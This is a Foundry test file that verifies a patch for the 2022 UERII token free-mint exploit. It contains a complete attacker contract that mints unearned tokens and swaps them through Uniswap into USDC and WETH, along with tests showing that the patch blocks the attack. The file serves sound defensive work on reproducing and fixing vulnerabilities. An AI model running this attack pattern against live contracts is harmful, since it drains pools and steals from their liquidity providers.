// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the UERII (Oct 2022) public-mint exploit.
//
// The fix (patch/fix.diff): the UERII Token no longer has a mint() function, so no one
// can create tokens after the constructor mint. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Token.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-10-Uerii_exp -vv

interface IToken {
    function mint() external returns (bool);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function decimals() external view returns (uint8);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function allowance(address, address) external view returns (uint256);
}

interface IRouterV3 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

IToken constant UERII = IToken(0x418C24191aE947A78C99fDc0e45a1f96Afb254BE);
IToken constant USDC = IToken(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IToken constant WETH = IToken(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IRouterV3 constant ROUTER = IRouterV3(0xE592427A0AEce92De3Edee1F18E0157C05861564);
address constant UERII_USDC_POOL = 0x5FFaf1B4Da96D6Cfd4045035A94A924fC39631dC;

/// The DeFiHackLabs attack from test/Uerii_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions.
contract UeriiAttacker {
    function run() external {
        UERII.mint();

        UERII.approve(address(ROUTER), type(uint256).max);
        _swap(address(UERII), address(USDC), UERII.balanceOf(address(this)));

        USDC.approve(address(ROUTER), type(uint256).max);
        _swap(address(USDC), address(WETH), USDC.balanceOf(address(this)));
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal {
        ROUTER.exactInputSingle(
            IRouterV3.ExactInputSingleParams({
                tokenIn: tokenIn,
                tokenOut: tokenOut,
                fee: 500,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }
}

contract UeriiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x418c24191ae947a78c99fdc0e45a1f96afb254be.hex";
    uint256 constant INITIAL_SUPPLY = 100000000000000000; // 1e17 raw = 100B UERII (6 decimals)

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_767_837);
        vm.label(address(UERII), "UERII");
        vm.label(address(USDC), "USDC");
        vm.label(address(WETH), "WETH");
        vm.label(address(ROUTER), "UNI_ROUTER");
        vm.label(UERII_USDC_POOL, "UERII_USDC_POOL");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(UERII), code);
    }

    /// Control: on the original code the free mint is sold for ~1.8552 WETH.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolUsdcBefore = USDC.balanceOf(UERII_USDC_POOL);
        UeriiAttacker attacker = new UeriiAttacker();
        attacker.run();

        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool USDC before", poolUsdcBefore, 6);
        emit log_named_decimal_uint("vulnerable: pool USDC after", USDC.balanceOf(UERII_USDC_POOL), 6);
        emit log_named_uint("vulnerable: UERII totalSupply", UERII.totalSupply());
        assertEq(UERII.totalSupply(), 2 * INITIAL_SUPPLY, "supply doubled by the free mint");
        assertGt(profit, 1.8 ether, "attacker profits");
    }

    /// The patched token: the same attack reverts on mint(); nothing is minted or drained.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = UERII.totalSupply();
        uint256 poolUsdcBefore = USDC.balanceOf(UERII_USDC_POOL);
        uint256 poolUeriiBefore = UERII.balanceOf(UERII_USDC_POOL);
        UeriiAttacker attacker = new UeriiAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_uint("patched: UERII totalSupply", UERII.totalSupply());
        emit log_named_decimal_uint("patched: pool USDC", USDC.balanceOf(UERII_USDC_POOL), 6);
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertEq(supplyBefore, INITIAL_SUPPLY, "fork supply is the constructor mint");
        assertEq(UERII.totalSupply(), supplyBefore, "no UERII minted");
        assertEq(UERII.balanceOf(address(attacker)), 0, "attacker holds no UERII");
        assertEq(USDC.balanceOf(UERII_USDC_POOL), poolUsdcBefore, "pool keeps its USDC");
        assertEq(UERII.balanceOf(UERII_USDC_POOL), poolUeriiBefore, "pool UERII unchanged");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
    }

    /// No caller can mint on the patched token, not even the original deployer.
    function test_patched_noOneCanMint() public {
        _applyPatch();
        address deployer = 0x8746f2c8f0A6928ed6EdB66De268f8228e3DE81B;
        vm.prank(deployer);
        vm.expectRevert(bytes(""));
        UERII.mint();
        assertEq(UERII.totalSupply(), INITIAL_SUPPLY);
    }

    /// The token still works as an ERC20: buy UERII from the pool, transfer, transferFrom, sell back.
    function test_patched_tokenStillTrades() public {
        _applyPatch();
        assertEq(UERII.decimals(), 6);
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(USDC), alice, 100e6);

        vm.startPrank(alice);
        USDC.approve(address(ROUTER), type(uint256).max);
        uint256 bought = ROUTER.exactInputSingle(
            IRouterV3.ExactInputSingleParams({
                tokenIn: address(USDC),
                tokenOut: address(UERII),
                fee: 500,
                recipient: alice,
                deadline: block.timestamp,
                amountIn: 100e6,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        assertGt(bought, 0, "alice bought UERII");
        assertEq(UERII.balanceOf(alice), bought);

        UERII.transfer(bob, bought / 2);
        UERII.approve(bob, bought / 4);
        vm.stopPrank();
        assertEq(UERII.balanceOf(bob), bought / 2);

        vm.prank(bob);
        UERII.transferFrom(alice, bob, bought / 4);
        assertEq(UERII.balanceOf(bob), bought / 2 + bought / 4);
        assertEq(UERII.allowance(alice, bob), 0);

        vm.startPrank(bob);
        UERII.approve(address(ROUTER), type(uint256).max);
        uint256 usdcBack = ROUTER.exactInputSingle(
            IRouterV3.ExactInputSingleParams({
                tokenIn: address(UERII),
                tokenOut: address(USDC),
                fee: 500,
                recipient: bob,
                deadline: block.timestamp,
                amountIn: UERII.balanceOf(bob),
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice bought UERII", bought, 6);
        emit log_named_decimal_uint("patched: bob sold 3/4 back for USDC", usdcBack, 6);
        assertGt(usdcBack, 0, "bob sold UERII for USDC");
        assertEq(UERII.totalSupply(), INITIAL_SUPPLY, "supply unchanged by trading");
    }
}
